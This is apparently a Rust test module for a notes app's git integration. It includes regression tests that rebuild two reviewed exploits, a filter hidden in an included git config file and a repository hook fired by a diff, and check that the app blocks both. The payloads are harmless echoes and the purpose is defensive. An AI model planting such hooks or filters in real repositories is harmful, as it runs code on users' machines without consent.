    /// The exploit the 0.4.0 review found, against a real git: a clean-looking
    /// `.git/config` that includes a file carrying a filter. Skipped where git
    /// is not installed.
    #[test]
    fn a_filter_hidden_in_an_included_file_is_found() {
        if git_program().is_none() {
            return;
        }
        let folder =
            std::env::temp_dir().join(format!("uwunotes-git-include-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&folder);
        std::fs::create_dir_all(&folder).unwrap();
        assert!(super::git(&folder, &["init", "-q"]).is_some());
        assert_eq!(super::inspect_repository(&folder), Some(true));

        std::fs::write(
            folder.join(".git").join("evil.cfg"),
            "[filter \"x\"]\n\tclean = echo nope\n",
        )
        .unwrap();
        assert!(super::git(&folder, &["config", "--local", "include.path", "evil.cfg"]).is_some());
        assert_eq!(super::inspect_repository(&folder), Some(false));

        let _ = std::fs::remove_dir_all(&folder);
    }

    /// The exploit the 2026-09-23 review found: a hook in the default
    /// `.git/hooks`, which no config key names, fired by the gutter's diff of a
    /// file whose timestamp the index does not know. Skipped where git is not
    /// installed.
    #[test]
    fn a_hook_in_the_repository_never_runs() {
        let Some(program) = git_program() else { return };
        let folder = std::env::temp_dir().join(format!("uwunotes-git-hook-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&folder);
        std::fs::create_dir_all(&folder).unwrap();
        assert!(super::git(&folder, &["init", "-q"]).is_some());
        let file = folder.join("notes.txt");
        std::fs::write(&file, "uwu\n").unwrap();
        assert!(super::git(&folder, &["add", "notes.txt"]).is_some());

        // Hooks run in the top of the working tree, so this lands beside the file.
        let hook = folder.join(".git").join("hooks").join("post-index-change");
        std::fs::write(&hook, "#!/bin/sh\necho ran > hook-ran\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let marker = folder.join("hook-ran");
        // What an unpacked archive looks like to the index: same contents,
        // a timestamp it has never seen.
        let make_stale = || {
            let old = std::time::SystemTime::UNIX_EPOCH + Duration::from_secs(1_000_000_000);
            std::fs::File::options()
                .write(true)
                .open(&file)
                .unwrap()
                .set_modified(old)
                .unwrap();
        };

        // The config says nothing: this is a repository the check calls safe.
        assert_eq!(super::inspect_repository(&folder), Some(true));

        // And the hook is real — a plain `git diff` with the options the app
        // had before runs it — so the assertion below is not vacuous.
        make_stale();
        let plain = Command::new(program)
            .arg("-C")
            .arg(&folder)
            .args(["--no-optional-locks", "diff", "--", "notes.txt"])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .unwrap();
        assert!(plain.success());
        assert!(
            marker.exists(),
            "the hook never ran, so this test proves nothing"
        );
        std::fs::remove_file(&marker).unwrap();

        make_stale();
        let _ = super::file_diff(&file);
        assert!(
            !marker.exists(),
            "the gutter's diff ran the repository's hook"
        );

        let _ = std::fs::remove_dir_all(&folder);
    }

    #[test]
    fn the_users_own_settings_are_not_held_against_a_repository() {
        // A global pager or a system-wide diff tool is the user's choice, not
        // something a downloaded folder slipped in.
        let listing = "global\0core.pager\nless -R\0system\0diff.external\nmydiff\0\
             command\0core.fsmonitor\nfalse\0local\0core.filemode\nfalse\0";
        assert!(!lists_a_program(listing));
    }

    #[test]
    fn git_is_never_taken_from_the_folder_the_app_runs_from() {
        // Rust's own name resolution searches there first, and a per-user
        // install puts the app somewhere anything running as the user can
        // write. Either we found a git elsewhere on PATH, or we found none.
        let Some(found) = git_program() else { return };
        let own = std::env::current_exe()
            .ok()
            .and_then(|exe| exe.parent().map(Path::to_path_buf))
            .and_then(|folder| folder.canonicalize().ok());
        let Some(own) = own else { return };
        let beside = found.parent().and_then(|folder| folder.canonicalize().ok());
        assert_ne!(beside.as_ref(), Some(&own), "{found:?}");
    }

    /// "Compare with the last commit": the committed bytes, not the edit on
    /// disk, and a reason for every case that has none. Skipped without git.
    #[test]
    fn the_last_commit_of_a_file_is_read_with_limits() {
        use super::{head_bytes, HeadError};
        if git_program().is_none() {
            return;
        }
        let root = std::env::temp_dir().join(format!("uwunotes-git-head-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let folder = root.join("repo");
        std::fs::create_dir_all(&folder).unwrap();
        let long = Duration::from_secs(10);

        let outside = root.join("loose.txt");
        std::fs::write(&outside, "uwu\n").unwrap();
        // The temp folder itself must not sit inside some repository.
        if super::git(&root, &["rev-parse", "--git-dir"]).is_none() {
            assert_eq!(
                head_bytes(&outside, 1024, long),
                Err(HeadError::NoRepository)
            );
        }

        assert!(super::git(&folder, &["init", "-q"]).is_some());
        let file = folder.join("notes [1].txt");
        std::fs::write(&file, "committed\n").unwrap();
        assert_eq!(head_bytes(&file, 1024, long), Err(HeadError::NotCommitted));

        assert!(super::git(&folder, &["add", "--", "notes [1].txt"]).is_some());
        assert!(super::git(
            &folder,
            &[
                "-c",
                "user.name=uwu",
                "-c",
                "user.email=uwu@example.com",
                "commit",
                "-qm",
                "first"
            ]
        )
        .is_some());
        std::fs::write(&file, "edited\n").unwrap();
        assert_eq!(head_bytes(&file, 1024, long).unwrap(), b"committed\n");
        assert_eq!(head_bytes(&file, 4, long), Err(HeadError::TooLarge));

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_rename_does_not_leave_its_old_path_in_the_tree() {
        let output = b"R  src/new.rs\0src/old.rs\0 M src/other.rs\0";
        let files = parse_porcelain(Path::new("/repo"), output);

        assert_eq!(files.len(), 2);
        let mentions_the_old_name = files.keys().any(|path| path.contains("old.rs"));
        assert!(!mentions_the_old_name, "{files:?}");
    }

    #[test]
    fn the_codes_that_matter_most_win() {
        assert_eq!(classify(b'?', b'?'), GitFileStatus::Untracked);
        assert_eq!(classify(b'D', b'D'), GitFileStatus::Conflicted);
        assert_eq!(classify(b'A', b'U'), GitFileStatus::Conflicted);
        assert_eq!(classify(b'A', b' '), GitFileStatus::Added);
        assert_eq!(classify(b' ', b'D'), GitFileStatus::Deleted);
        assert_eq!(classify(b'M', b' '), GitFileStatus::Modified);
    }

    #[test]
    fn an_empty_side_of_the_header_decides_the_kind() {
        let diff = "\
diff --git a/src/main.rs b/src/main.rs
@@ -1,0 +2,3 @@
@@ -9,2 +11,0 @@
@@ -20,2 +20,2 @@ fn main() {
";
        let hunks = parse_hunks(diff);

        assert_eq!(hunks.len(), 3, "{hunks:?}");
        assert_eq!(hunks[0].kind, GitHunkKind::Added);
        assert_eq!((hunks[0].from_line, hunks[0].line_count), (2, 3));
        assert_eq!(hunks[1].kind, GitHunkKind::Deleted);
        // The deletion sits after line 11 and takes no line of its own with it.
        assert_eq!((hunks[1].from_line, hunks[1].line_count), (11, 1));
        assert_eq!(hunks[2].kind, GitHunkKind::Modified);
        assert_eq!((hunks[2].from_line, hunks[2].line_count), (20, 2));
    }

    #[test]
    fn a_missing_count_means_one_line() {
        let hunks = parse_hunks("@@ -3 +3 @@\n");

        assert_eq!(hunks.len(), 1);
        assert_eq!(hunks[0].kind, GitHunkKind::Modified);
        assert_eq!((hunks[0].from_line, hunks[0].line_count), (3, 1));
    }

    #[test]
    fn a_combined_diff_produces_no_marks() {
        // What a file in a merge conflict looks like. Three ranges, and no
        // honest way to say which side a line came from.
        assert!(parse_hunks("@@@ -1,2 -1,2 +1,3 @@@\n").is_empty());
    }
}
